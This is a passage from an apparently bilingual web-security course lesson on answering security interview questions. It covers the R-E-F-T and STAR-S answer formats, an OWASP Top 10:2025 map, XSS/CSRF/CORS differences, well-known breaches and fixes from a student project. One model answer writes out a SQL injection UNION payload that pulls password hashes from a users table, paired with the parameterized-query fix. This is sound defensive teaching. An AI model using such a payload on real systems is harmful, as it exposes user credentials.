<li>Write a 5-bullet <strong>STAR-S</strong> note (Situation, Threat, Action, Result, Safeguard) for one real security fix you have made or will make in your own project so it is ready for your OJT interview and SWP391 defense.</li>
</ol>
<p><strong>Done when:</strong> Your extended test suite in the local copy of <code>04-interview-defense-tests.mjs</code> passes <code>8/8</code> green, and you have both a timed 60-second R-E-F-T verbal rehearsal and a written 5-bullet STAR-S story ready for Chapter 10's lab (<a href="/courses/web-security/learn?lessonSlug=sec-10-5-lab">Lesson 10.5</a>).</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">R-E-F-T framework</span><span class="v">A 4-step structure for concise security interview answers: Root cause &rarr; Exploit &amp; impact &rarr; Fix at root &rarr; Test &amp; trade-off.</span></div>
<div class="kv"><span class="k">STAR-S storytelling</span><span class="v">Situation, Threat, Action, Result, Safeguard — a structured format for presenting a real security fix from your own project.</span></div>
<div class="kv"><span class="k">JWT <code>alg: none</code> / algorithm confusion</span><span class="v">Token-verification bugs where trusting the client-supplied JWT header lets an attacker bypass or forge signatures.</span></div>
<div class="kv"><span class="k">Token / <code>roleVersion</code> revocation</span><span class="v">Embedding a version counter in JWTs and checking it against DB/Redis so password resets or forced logouts invalidate old tokens immediately.</span></div>
<div class="kv"><span class="k">Pre-account hijacking</span><span class="v">An OAuth account-merge flaw where an attacker pre-registers an unverified account with a victim's email and keeps access after the victim signs in via OAuth.</span></div>
<div class="kv"><span class="k">Timing-safe comparison</span><span class="v">Constant-time byte comparison (<code>crypto.timingSafeEqual</code>) preventing attackers from guessing secrets or HMAC signatures via response-time differences.</span></div>
<div class="kv"><span class="k">Fail closed</span><span class="v">Designing error handlers so any unexpected failure denies access by default rather than accidentally letting requests through (OWASP A10:2025).</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Interviewers grade how you trace trust boundaries, impact, root-cause fixes, and trade-offs — use <strong>R-E-F-T</strong> to keep every answer under 60 seconds and razor-sharp.</li>
<li>Know the <strong>OWASP Top 10:2025</strong> map (especially SSRF merged into A01:2025, new A03:2025 Software Supply Chain Failures, and new A10:2025 Mishandling of Exceptional Conditions) and never confuse XSS, CSRF, and CORS.</li>
<li>Back key risks with verified real-world incidents (Equifax 2017, Capital One 2019, Log4Shell 2021, MOVEit 2023) and prepare one concrete <strong>STAR-S</strong> story from your own project.</li>
<li>In live-coding audits, walk the 6 mental checkpoints: AuthN/JWT hygiene, per-record AuthZ (IDOR), parameterized SQL/escaped HTML, cookie/CSRF/CORS flags, SSRF/upload/secrets hygiene, and fail-closed tests.</li>
<li>Avoid classic half-fixes: UUIDs do not replace ownership checks, <code>localStorage</code> deletion does not revoke a stolen JWT, CORS does not stop <code>curl</code>, and <code>git revert</code> does not undo a leaked <code>.env</code>.</li>
<li>Never bluff when you hit an unknown detail — reason from first principles, be transparent, and pair your fixes with automated regression tests (<code>node:test</code> / Spring Security tests).</li>
</ul>

<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-5-lab">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Next lesson: 10.5 — Lab Chapter 10 + Project Milestone 10</span><span class="lc-sub">Put your checklist, scanner triage, manual code review, and interview defense skills together on a complete project audit.</span></span>
</a>
<a class="link-card" href="/courses/interview-prep">
  <span class="lc-ico">💼</span>
  <span class="lc-body"><span class="lc-title">Related course: IT Interview Prep</span><span class="lc-sub">Practice full backend interview rounds, CV storytelling, and behavioral/technical communication for OJT and junior roles.</span></span>
</a>
<a class="link-card" href="/courses/authentication">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Related course: Authentication</span><span class="lc-sub">Deepen your mastery of password hashing, sessions, JWT rotation, OAuth 2.0, PKCE, and passkeys for Auth interview rounds.</span></span>
</a>
<a class="link-card" href="/courses/tieng-anh-ky-thuat-di-lam">
  <span class="lc-ico">🗣️</span>
  <span class="lc-body"><span class="lc-title">Related course: Technical English at Work</span><span class="lc-sub">Build confidence explaining architecture, code reviews, and security fixes in short, clear English sentences during interviews.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — Official Standard</span><span class="lc-sub">Review all ten 2025 categories and their official mappings from 2021 before your technical interview.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">OWASP Node.js Security Cheat Sheet</span><span class="lc-sub">Concise official reference for Node.js/Express hardening patterns commonly tested in backend interviews.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍪</span>
  <span class="lc-body"><span class="lc-title">OWASP Session Management Cheat Sheet</span><span class="lc-sub">Authoritative guide on cookie flags, session timeouts, token revocation, and login/logout security trade-offs.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 10 · Bài 10.4 · Rà soát bảo mật cho dự án của bạn</span>
<h2>Phỏng vấn bảo mật kiểm tra cách bạn tư duy trước đòn tấn công, không phải tốc độ thuộc lòng định nghĩa</h2>
<p class="lead">Xuyên suốt từ Chương 1 đến Chương 10, bạn đã tự tay phá, vá, chạy công cụ quét và rà soát mã nguồn thật. Thế nhưng rất nhiều ứng viên viết được tính năng Express, Next.js hay Spring Boot khá tốt lại đứng hình ngay khi phỏng vấn viên hỏi: <em>"Làm sao thu hồi một JWT đã bị lộ?"</em>, <em>"XSS, CSRF và CORS khác nhau ở đâu?"</em>, hoặc dán lên màn hình một đoạn route 50 dòng rồi bảo <em>"Bạn soi giúp anh các lỗ hổng bảo mật trong đoạn này."</em> Trong bài này, bạn sẽ nắm khung trả lời 4 bước gọn sắc (<strong>R-E-F-T</strong>), làm chủ ba ngân hàng câu hỏi hay gặp nhất (OWASP Top 10:2025, Xác thực/Phiên/JWT và tình huống kiến trúc/sự cố thực tế), chạy 4 bài lab phỏng vấn ngay trên <code>127.0.0.1</code> (soi 5 lỗi live-coding, bản vá hoàn chỉnh, lab đánh đổi Xác thực/Phiên và bộ 7 bài test hồi quy <code>node:test</code>), sẵn sàng cho phỏng vấn thực tập OJT, backend fresher và hội đồng bảo vệ đồ án.</p>

<h3>1. Vì sao thuộc lòng định nghĩa vẫn trượt — liên tưởng thi bằng lái và khung trả lời R-E-F-T</h3>
<p>Hãy hình dung buổi phỏng vấn bảo mật giống như kỳ thi sa hình lấy bằng lái xe. Không giám khảo nào phát bằng chỉ vì bạn đọc vanh vách <em>"đèn đỏ dừng lại, đèn vàng đi chậm"</em>. Họ cho bạn ngồi sau vô lăng ngay ngã tư đông xe để xem bạn có phát hiện chiếc xe máy cắt ngang đầu xe không, có phanh kịp lúc không và có giải thích được vì sao phải nhìn gương trước khi đánh lái không. Phỏng vấn kỹ thuật cũng y hệt: trả lời <em>"SQL injection là kẻ xấu chèn câu SQL vào input"</em> gần như không có điểm. Phỏng vấn viên muốn thấy bạn nhận diện được <strong>ranh giới tin cậy (trust boundary)</strong> bị vỡ ở đâu, chỉ ra kẻ xấu lấy được gì thật sự, chọn cách vá tận gốc thay vì vá tạm, và nắm rõ mặt đánh đổi (trade-off).</p>
<p>Bạn sẽ gặp các câu hỏi bảo mật trong ba tình huống rất gần sắp tới: (1) buổi <strong>phỏng vấn thực tập OJT / backend fresher</strong> cho đội Node.js hoặc Java/Spring Boot; (2) buổi <strong>bảo vệ đồ án nhóm SWP391</strong> khi thầy cô hỏi làm sao hệ thống chặn sinh viên A đọc đơn hàng của sinh viên B hay tự sửa giá tiền; và (3) các buổi <strong>review Pull Request và rà soát an toàn</strong> ngay khi bước vào dự án thật ở công ty.</p>
<p><strong>Nếu bạn ghi tính năng bảo mật vào CV mà không chuẩn bị câu hỏi xoáy thì sao?</strong> Thử tưởng tượng bạn viết trong CV: <em>"Tự xây dựng xác thực bằng JWT và tải tệp lên Cloudflare R2"</em>. Chỉ sau mười giây, người phỏng vấn sẽ hỏi ngay: <em>"Em lưu JWT ở đâu bên frontend? Nếu người dùng đổi mật khẩu thì JWT cũ còn dùng được không? Nếu có người tải tệp SVG chứa JavaScript lên bucket R2 của em thì sao?"</em> Nếu bạn ấp úng hoặc đoán bừa, họ sẽ nghĩ bạn chỉ chép mã mà không hiểu bản chất. Ngược lại, nếu bạn trả lời mạch lạc trong 45 giây theo một khung rõ ràng — kèm cách bạn viết test kiểm chứng — bạn sẽ nổi bật hẳn so với phần lớn ứng viên mới ra trường.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1 · R</span><span class="lz-t">Root cause — Nguyên nhân gốc (1 câu)</span><span class="lz-d">Gọi đúng tên ranh giới bị vỡ và gắn mã OWASP Top 10:2025 (ví dụ: "Nối thẳng dữ liệu chưa tin cậy vào chuỗi lệnh SQL — A05:2025 Injection").</span></div>
<div class="lz-step"><span class="lz-k">Bước 2 · E</span><span class="lz-t">Exploit &amp; impact — Khai thác &amp; hậu quả</span><span class="lz-d">Đưa ra một payload (chuỗi tấn công) hoặc request sửa đổi cụ thể và nói rõ kẻ xấu lấy được gì (bảng mật khẩu băm, hoá đơn người khác, quyền admin, khoá cloud).</span></div>
<div class="lz-step"><span class="lz-k">Bước 3 · F</span><span class="lz-t">Fix — Vá tận gốc</span><span class="lz-d">Nêu chính xác cách sửa phía server (truy vấn tham số hoá, lọc chủ sở hữu theo từng bản ghi, cookie <code>HttpOnly</code>, danh sách trắng) cộng một lớp phòng thủ chiều sâu.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4 · T</span><span class="lz-t">Test &amp; trade-off — Kiểm chứng &amp; đánh đổi</span><span class="lz-d">Nhắc bài test hồi quy (regression test) khoá lỗi trong CI và một điểm tinh tế (ví dụ: thu hồi JWT cần kiểm phiên bản trong DB/Redis; chỉ đổi sang UUID không vá được IDOR).</span></div>
</div>

<p>Các câu hỏi bảo mật trong phỏng vấn backend thường đi theo năm tầng khá dễ đoán. Biết câu hỏi đang ở tầng nào giúp bạn điều chỉnh độ sâu câu trả lời vừa vặn:</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Tầng 1 · Nền tảng Web &amp; OWASP</span><span class="lz-v">SQLi, XSS, CSRF, CORS, IDOR/BOLA, SSRF và điểm mới của OWASP Top 10:2025 so với 2021. Gần như mọi buổi phỏng vấn OJT và fresher đều mở màn ở đây.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 2 · Xác thực, Mật mã &amp; Phiên</span><span class="lz-v">So sánh băm (hashing) / mã hoá (encryption) / mã hoá định dạng (encoding), <code>scrypt</code>/<code>argon2</code>/<code>bcrypt</code> + salt, cờ cookie (<code>HttpOnly</code>, <code>Secure</code>, <code>SameSite</code>), nơi lưu &amp; thu hồi JWT, bẫy OAuth 2.0.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 3 · Live Code Review (Soi mã trực tiếp)</span><span class="lz-v">Phỏng vấn viên chia sẻ màn hình một hàm route dài 30–60 dòng và yêu cầu bạn chỉ ra lỗ hổng, mô tả cách khai thác và sửa trực tiếp các dòng hở.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 4 · Kiến trúc &amp; Vận hành</span><span class="lz-v">Lộ <code>.env</code> lên Git, thiết kế tải tệp S3/R2 an toàn, phân loại cảnh báo <code>npm audit</code>, giới hạn tốc độ (rate limit) sau nginx, ghi log không rò token, header bảo mật và CSP.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 5 · Trải nghiệm thật (STAR-S)</span><span class="lz-v">"Hãy kể về một lỗi bảo mật thật mà bạn từng phát hiện, phòng ngừa hoặc vá trong dự án của mình." Đây là chỗ kinh nghiệm làm lab và dự án thật áp đảo lý thuyết suông.</span></div>
</div>

<h3>2. Góc kẻ xấu: bốn sự cố thật và phát hiện từ dự án sinh viên giúp câu trả lời nặng ký</h3>
<p>Khi phỏng vấn viên hỏi <em>"Vì sao SSRF nguy hiểm?"</em> hay <em>"Tại sao phải quan tâm thư viện cũ?"</em>, việc dẫn kèm một sự cố thật đã được kiểm chứng sẽ chứng minh bạn hiểu thiệt hại thực tế ngoài đời chứ không chỉ đọc lướt tối hôm trước. Hãy nhớ rõ cơ chế gốc — không cần học thuộc con số vụn — của bốn sự cố công khai nổi tiếng này:</p>
<ul>
<li><strong>Equifax (2017 — <code>CVE-2017-5638</code>, Apache Struts):</strong> Một lỗ hổng thực thi mã từ xa đã biết trong framework web Apache Struts dù đã có bản vá công khai, nhưng cổng dịch vụ công khai chưa được cập nhật kịp thời khiến kẻ tấn công trích xuất lượng lớn dữ liệu cá nhân nhạy cảm. <em>Dùng khi phỏng vấn hỏi về:</em> <strong>A03:2025 Software Supply Chain Failures (Lỗi chuỗi cung ứng phần mềm)</strong>, quét phụ thuộc (<code>npm audit</code>, Dependabot) và quy trình vá lỗ hổng (<a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Bài 8.1</a>).</li>
<li><strong>Capital One (2019 — SSRF tới dịch vụ metadata AWS EC2 <code>169.254.169.254</code>):</strong> Tường lửa ứng dụng web cấu hình sai cho phép đòn Server-Side Request Forgery (SSRF — giả mạo yêu cầu phía server) chạm tới địa chỉ metadata nội bộ của AWS và lấy được khoá IAM tạm thời để đọc dữ liệu trong các bucket S3. <em>Dùng khi phỏng vấn hỏi về:</em> <strong>A01:2025 Broken Access Control (Phân quyền hỏng)</strong> (chú ý: SSRF trước đây là A10:2021 nay đã gộp vào A01:2025!), bảo vệ metadata đám mây (IMDSv2) và quyền tối thiểu IAM (<a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Bài 6.1</a>).</li>
<li><strong>Log4Shell (2021 — <code>CVE-2021-44228</code>, Apache Log4j 2):</strong> Việc ghi log các header HTTP chưa tin cậy như <code>User-Agent</code> qua phiên bản Log4j dính lỗi kích hoạt tra cứu JNDI (Java Naming and Directory Interface — giao diện tra cứu dịch vụ của Java) tới máy chủ kẻ xấu, dẫn tới thực thi mã từ xa (RCE — Remote Code Execution). <em>Dùng khi phỏng vấn hỏi về:</em> bảo mật Java/Spring Boot, log injection (tiêm log) và rủi ro thư viện phụ thuộc bắc cầu dính CVE cần theo dõi qua advisory/SBOM (<a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Bài 8.1</a>, <a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Bài 8.3</a>, <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Bài 9.1</a>).</li>
<li><strong>MOVEit Transfer (2023 — <code>CVE-2023-34362</code>, Progress Software):</strong> Lỗ hổng SQL injection nghiêm trọng trong phần mềm truyền tệp doanh nghiệp cho phép kẻ tấn công chưa đăng nhập chạy lệnh SQL tuỳ ý và chiếm quyền hệ thống tại nhiều tổ chức. <em>Dùng khi phỏng vấn hỏi về:</em> vì sao <strong>A05:2025 Injection</strong> (trước là A03:2021) vẫn gây hậu quả nặng nề ngay cả trên phần mềm thương mại lớn (<a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Bài 1.1</a>).</li>
</ul>

<div class="note-ct"><strong>Biến phát hiện từ một dự án sinh viên thật thành câu chuyện phỏng vấn STAR-S:</strong> Hãy xem bốn phát hiện bảo mật thật từng ghi nhận trong một dự án sinh viên đang chạy production (khi đi phỏng vấn, tuyệt đối không tiết lộ khoá bí mật hay tên miền riêng tư — hãy trình bày kiến trúc, mối đe doạ và cách vá ở dạng khái quát; hai phát hiện 1–2 được tái hiện trong Demo 3–4 bên dưới, còn hai phát hiện 3–4 là ví dụ trích từ dự án thật, không có trong demo cục bộ của bài):
<ul>
<li><strong>1. Đổi mật khẩu nhưng không thu hồi được JWT / refresh token cũ:</strong> Đường đổi mật khẩu đã tăng cột <code>roleVersion</code> trong CSDL và Socket.IO có kiểm tra, nhưng middleware xác thực REST và tuyến <code>/auth/refresh</code> lại chưa từng đối chiếu <code>roleVersion</code> trong JWT với CSDL — nên token bị lộ ở máy khác vẫn gọi API và gia hạn tới 30 ngày. <em>Cách sửa:</em> đưa hàm kiểm tra hiệu lực phiên dùng chung (trả <code>401 SESSION_REVOKED</code>) vào mọi nhánh REST và làm mới token, thêm nút "Đăng xuất mọi thiết bị khác", kèm test CSDL chứng minh token cũ mất hiệu lực ngay.</li>
<li><strong>2. Chiếm tài khoản trước khi gộp OAuth — pre-account hijacking (phát hiện khi đọc mã nguồn, chưa xảy ra thật):</strong> Khi gộp đăng nhập Google/Facebook/Apple vào một tài khoản email/mật khẩu <em>chưa xác thực email</em>, mã đặt <code>emailVerified: true</code> nhưng vẫn giữ nguyên mật khẩu cũ, khiến kẻ lập tài khoản trước đó bỗng đăng nhập được. <em>Cách sửa:</em> xoá trắng <code>password = null</code> mỗi khi gộp OAuth vào tài khoản chưa xác thực (đồng thời sửa luôn lỗi so sánh chuỗi bí mật bằng <code>===</code> trên tuyến nội bộ <code>/role</code> sang <code>crypto.timingSafeEqual</code>).</li>
<li><strong>3. Luồng URL ký sẵn (presigned URL) ký thẳng kiểu tệp client khai &amp; khoá tệp không kiểm chủ (ví dụ trích từ dự án thật, không có trong demo của bài; tái hiện trên MinIO lab, chưa thấy khai thác trên production):</strong> Hai luồng tạo URL ký sẵn ký nguyên <code>ContentType</code> do client gửi (cho phép tải nội dung chủ động như HTML/SVG/JS) và tuyến hoàn tất upload chấp nhận key của người khác mà không đối chiếu chủ. <em>Cách sửa:</em> dồn về một hàm chuẩn hoá kiểu an toàn duy nhất hạ các kiểu chủ động thành <code>application/octet-stream</code> và kiểm quyền sở hữu khoá tệp (key lưu trong CSDL gắn <code>user_id</code>, so khớp tiền tố <code>key = uploads/&lt;userId&gt;/...</code> — trong dự án đó đặt tên hàm kiểm là <code>keyBelongsToUser</code>) ở cả API hoàn tất lẫn cron dọn tệp rác định kỳ để không bị lừa xoá nhầm tệp của người khác.</li>
<li><strong>4. Lộ khoá API bên thứ ba xuống trình duyệt (ví dụ trích từ dự án thật, không có trong demo của bài):</strong> Đặt khoá dạng <code>NEXT_PUBLIC_*</code> khiến khoá bị nhúng thẳng vào gói JavaScript gửi xuống trình duyệt và hỏng khi thiếu biến lúc build. <em>Cách sửa:</em> đi qua một tuyến proxy ở backend để khoá nằm hoàn toàn trong biến môi trường runtime phía server (<a href="/courses/web-security/learn?lessonSlug=sec-7-4-frontend">Bài 7.4</a>).</li>
</ul>
<p><strong>Cách kể bất kỳ tình huống nào ở trên trong 60 giây theo công thức STAR-S:</strong> <em>Situation (Bối cảnh)</em>: ứng dụng Node/Express + PostgreSQL dùng JWT và OAuth &rarr; <em>Threat (Mối đe doạ)</em>: kẻ cầm token lộ vẫn có thể gia hạn sau khi chủ tài khoản đổi mật khẩu &rarr; <em>Action (Hành động)</em>: đối chiếu <code>roleVersion</code> ở cả middleware xác thực lẫn tuyến refresh, trả về <code>401 SESSION_REVOKED</code> &rarr; <em>Result (Kết quả)</em>: token cũ chết ngay lập tức sau khi đổi mật khẩu &rarr; <em>Safeguard (Phòng ngừa tái diễn)</em>: thêm test hồi quy chạy với CSDL thật để các tuyến sau không bao giờ quên kiểm tra.</p>
</div>

<h3>3. Ngân hàng câu hỏi A: OWASP Top 10:2025 và các lỗ hổng web cốt lõi</h3>
<p>Trước hết, hãy nắm chắc bản đồ <strong>OWASP Top 10:2025 mới nhất</strong> và sự thay đổi so với bản 2021. Rất nhiều phỏng vấn viên vẫn quen số thứ tự bản 2021 (như A03 Injection hay A10 SSRF), nên khi bạn nói được <em>cả</em> vị trí năm 2025 lẫn sự dịch chuyển từ 2021, bạn sẽ ghi điểm ngay về độ cập nhật:</p>

<table>
<thead>
<tr><th>OWASP Top 10:2025</th><th>Thay đổi so với bản 2021</th><th>Câu chốt 1 dòng cho phỏng vấn</th></tr>
</thead>
<tbody>
<tr><td><strong>A01:2025 Broken Access Control (Phân quyền hỏng)</strong></td><td>Giữ số 1; <strong>SSRF (A10:2021) đã gộp vào đây</strong></td><td>Kiểm xác thực, vai trò VÀ chủ sở hữu từng bản ghi ở server; lọc danh sách trắng URL gọi ra ngoài.</td></tr>
<tr><td><strong>A02:2025 Security Misconfiguration (Cấu hình bảo mật sai)</strong></td><td>Tăng từ A05:2021</td><td>Bật đủ header bảo mật (CSP, HSTS, <code>nosniff</code>), CORS chặt, bỏ mật khẩu mặc định, tắt stack trace ở production.</td></tr>
<tr><td><strong>A03:2025 Software Supply Chain Failures (Lỗi chuỗi cung ứng phần mềm)</strong></td><td><strong>Mục mới</strong> (mở rộng từ A06:2021)</td><td>Khoá lockfile, phân loại <code>npm audit</code>, bật Dependabot/Renovate, cảnh giác script <code>postinstall</code> và gói giả tên.</td></tr>
<tr><td><strong>A04:2025 Cryptographic Failures (Lỗi mật mã)</strong></td><td>Đổi từ A02:2021</td><td>HTTPS toàn tuyến, băm mật khẩu chậm có cost factor kèm salt (<code>Argon2id</code>/<code>scrypt</code> tốn bộ nhớ — memory-hard, hoặc <code>bcrypt</code> với cost &ge; 12), giữ bí mật ngoài Git.</td></tr>
<tr><td><strong>A05:2025 Injection (Tiêm mã/lệnh)</strong></td><td>Đổi từ A03:2021</td><td>Truy vấn SQL/ORM tham số hoá, không nối chuỗi lệnh shell, thoát ký tự HTML đúng ngữ cảnh để chặn XSS.</td></tr>
<tr><td><strong>A06:2025 Insecure Design (Thiết kế kém an toàn)</strong></td><td>Đổi từ A04:2021</td><td>Mô hình hoá mối đe doạ sớm, đặt server làm nguồn chân lý cho giá tiền/luồng nghiệp vụ, rate limit ngay từ thiết kế.</td></tr>
<tr><td><strong>A07:2025 Authentication Failures (Lỗi xác thực)</strong></td><td>Giữ vị trí A07:2021</td><td>Chính sách mật khẩu mạnh, chống dò mật khẩu, MFA/passkey, thu hồi phiên/JWT, gộp OAuth an toàn.</td></tr>
<tr><td><strong>A08:2025 Software or Data Integrity Failures (Lỗi toàn vẹn phần mềm/dữ liệu)</strong></td><td>Giữ vị trí A08:2021</td><td>Xác minh chữ ký webhook (HMAC), tránh deserialize không an toàn, kiểm toàn vẹn gói build CI/CD.</td></tr>
<tr><td><strong>A09:2025 Security Logging and Alerting Failures (Lỗi ghi log &amp; cảnh báo)</strong></td><td>Giữ vị trí A09:2021</td><td>Ghi log lỗi xác thực/phân quyền kèm <code>requestId</code>, không log bí mật/token, cảnh báo khi 401/403 tăng đột biến.</td></tr>
<tr><td><strong>A10:2025 Mishandling of Exceptional Conditions (Xử lý ngoại lệ kém)</strong></td><td><strong>Mục mới</strong></td><td>Đóng an toàn khi lỗi (fail closed — từ chối mặc định), tránh để sót tệp mồ côi/trạng thái dở dang, ẩn stack trace nội bộ.</td></tr>
</tbody>
</table>

<p>Tiếp theo, hãy thuộc lòng <strong>bộ ba bị nhầm lẫn nhiều nhất trong mọi buổi phỏng vấn web: XSS vs. CSRF vs. CORS</strong> qua bảng 4 dòng sau:</p>

<table>
<thead>
<tr><th>Tiêu chí</th><th>XSS (Cross-Site Scripting — chèn script)</th><th>CSRF (Cross-Site Request Forgery — giả mạo yêu cầu)</th><th>CORS (Cross-Origin Resource Sharing — chia sẻ tài nguyên khác nguồn)</th></tr>
</thead>
<tbody>
<tr><td><strong>Bản chất là gì?</strong></td><td>Một <strong>đòn tấn công</strong>: kẻ xấu chèn JavaScript chạy ngay trong trình duyệt nạn nhân dưới tên miền (origin) của bạn.</td><td>Một <strong>đòn tấn công</strong>: trang độc hại lừa trình duyệt nạn nhân tự gửi request mang sẵn cookie đăng nhập sang trang của bạn.</td><td>Một <strong>cơ chế bảo vệ của trình duyệt</strong>: các header phản hồi cho biết trang khác nguồn nào được phép <em>đọc</em> dữ liệu từ API của bạn.</td></tr>
<tr><td><strong>Ai bị lừa?</strong></td><td>Trình duyệt tin và chạy nội dung độc hại trả về từ <em>chính trang của bạn</em>.</td><td><em>Server của bạn</em> tin một request thay đổi dữ liệu do trình duyệt nạn nhân gửi mà nạn nhân không hay biết.</td><td>Cấu hình sai (ví dụ phản chiếu mọi <code>Origin</code> kèm <code>Credentials: true</code>) khiến trang lạ đọc được phản hồi API riêng tư.</td></tr>
<tr><td><strong>Kẻ xấu làm được gì?</strong></td><td>Toàn quyền JS trên trang bạn: đọc DOM, đánh cắp token trong <code>localStorage</code>, gọi mọi API và đọc kết quả.</td><td>Kích hoạt hành động (chuyển tiền, đổi email) nếu cookie tự đính kèm, nhưng thường <em>không</em> đọc được phản hồi.</td><td>Bản thân CORS không phải tấn công; cấu hình sai mới phá vỡ rào chắn đọc dữ liệu của Chính sách cùng nguồn (SOP — Same-Origin Policy).</td></tr>
<tr><td><strong>Cách phòng chính</strong></td><td>Thoát ký tự HTML đúng ngữ cảnh, làm sạch HTML giàu bằng DOMPurify, bật CSP chặt, để token phiên trong cookie <code>HttpOnly</code>.</td><td>Cookie <code>SameSite=Lax</code>/<code>Strict</code> + token chống CSRF (hoặc dùng Bearer token không gửi qua cookie) + không thay đổi dữ liệu bằng <code>GET</code>.</td><td>Liệt kê rõ danh sách trắng các origin tin cậy; không bao giờ phản chiếu tuỳ tiện <code>Origin</code> kèm <code>Access-Control-Allow-Credentials: true</code>.</td></tr>
</tbody>
</table>

<p>Dưới đây là <strong>6 câu hỏi hàng đầu của Ngân hàng A</strong> trả lời mẫu theo khung R-E-F-T:</p>
<ol>
<li><strong>"SQL injection hoạt động thế nào, và vì sao truy vấn tham số hoá (parameterized query) tốt hơn tự lọc dấu nháy đơn?"</strong><br>
<em>R-E-F-T:</em> <strong>(R)</strong> Nối trực tiếp dữ liệu người dùng vào chuỗi SQL khiến dữ liệu thoát ra thành lệnh SQL (<strong>A05:2025 Injection</strong>, trước là A03:2021). <strong>(E)</strong> Truyền <code>' UNION SELECT email, password_hash FROM users --</code> vào ô tìm kiếm sẽ lộ toàn bộ bảng người dùng. <strong>(F)</strong> Truy vấn tham số hoá (<code>?</code> / <code>&#36;1</code>, hoặc các hàm chuẩn của Prisma) gửi riêng khung lệnh SQL và giá trị tham số nên bộ phân tích CSDL không bao giờ coi dữ liệu là cú pháp lệnh — còn tự lọc dấu nháy dễ bị vượt qua ở cột số, mã hoá khác hoặc làm hỏng tên hợp lệ. <strong>(T)</strong> Thêm test hồi quy với payload <code>UNION</code> và cấp quyền tối thiểu cho tài khoản CSDL (<a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Bài 1.1</a>).</li>
<li><strong>"Kể tên 3 loại XSS và cách phòng thủ cho ứng dụng Node + React/Next.js?"</strong><br>
<em>R-E-F-T:</em> <strong>(R)</strong> Stored XSS lưu mã độc vào CSDL; Reflected XSS phản chiếu thẳng input trong phản hồi HTTP; DOM XSS đưa dữ liệu chưa tin cậy bên client vào đích DOM nguy hiểm như <code>innerHTML</code>. <strong>(E)</strong> Mã chạy dưới origin của bạn, đánh cắp JWT trong <code>localStorage</code> hoặc mạo danh gọi API. <strong>(F)</strong> Dựa vào cơ chế tự thoát ký tự của JSX/template, tránh <code>dangerouslySetInnerHTML</code> (hoặc lọc HTML/Markdown bằng DOMPurify / <code>sanitize-html</code>), kiểm giao thức liên kết (chặn <code>javascript:</code>), bật <code>Content-Security-Policy</code> chặt và đặt phiên trong cookie <code>HttpOnly</code>. <strong>(T)</strong> Viết test khẳng định chuỗi <code>&lt;script&gt;</code> bị thoát thành thực thể HTML và phản hồi có header CSP (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a>, <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>).</li>
<li><strong>"Giải thích IDOR / BOLA. Đổi ID số tăng dần sang UUID có vá được lỗi này không?"</strong><br>
<em>R-E-F-T:</em> <strong>(R)</strong> Broken Object Level Authorization (phân quyền sai ở cấp đối tượng — <strong>A01:2025</strong>) xảy ra khi API đã kiểm đăng nhập nhưng tra/sửa bản ghi theo ID mà quên kiểm người gọi có phải chủ bản ghi không. <strong>(E)</strong> Tài khoản An dùng token hợp lệ gọi <code>GET /api/invoices/inv-2</code> và đọc được hoá đơn học phí của Bình. <strong>(F)</strong> Luôn khoá truy vấn phía server bằng <code>WHERE id = ? AND owner_id = ?</code> với <code>req.user.id</code> từ phiên xác thực (hoặc kiểm vai trò admin rõ ràng). <strong>(T)</strong> UUID chỉ làm ID khó đoán hơn — nó vẫn có thể lộ qua log, header Referer hay link chia sẻ, nên chỉ là lớp bổ sung chứ tuyệt đối không thay thế kiểm chủ sở hữu ở server (<a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Bài 3.1</a>).</li>
<li><strong>"Cờ cookie <code>SameSite=Lax</code> có diệt hoàn toàn được CSRF không?"</strong><br>
<em>R-E-F-T:</em> <strong>(R)</strong> Đặt tường minh <code>SameSite=Lax</code> khiến trình duyệt không gửi cookie trong các request <code>POST</code>/<code>PUT</code>/<code>DELETE</code> hay <code>fetch</code> nền từ trang ngoài, chặn được CSRF qua form thông thường (lưu ý nhỏ: nếu bạn <em>bỏ trống</em> thuộc tính <code>SameSite</code> và ỷ lại mặc định của Chrome, Chrome có ngoại lệ "Lax+POST" tạm thời khoảng 2 phút cho POST chéo trang cấp cao nhất — vì vậy luôn khai báo <code>SameSite=Lax</code> tường minh). <strong>(E)</strong> Tuy nhiên <code>SameSite=Lax</code> vẫn gửi cookie với điều hướng <code>GET</code> cấp cao nhất (nên route <code>GET /delete?id=5</code> làm đổi dữ liệu vẫn dính) và không chặn request từ tên miền con (subdomain) bị chiếm quyền trên cùng site. <strong>(F)</strong> Giữ <code>GET</code> chỉ để đọc, bật <code>SameSite=Lax</code> (hoặc <code>Strict</code>) tường minh, và kèm token chống CSRF (hoặc kiểm header tuỳ biến / Fetch 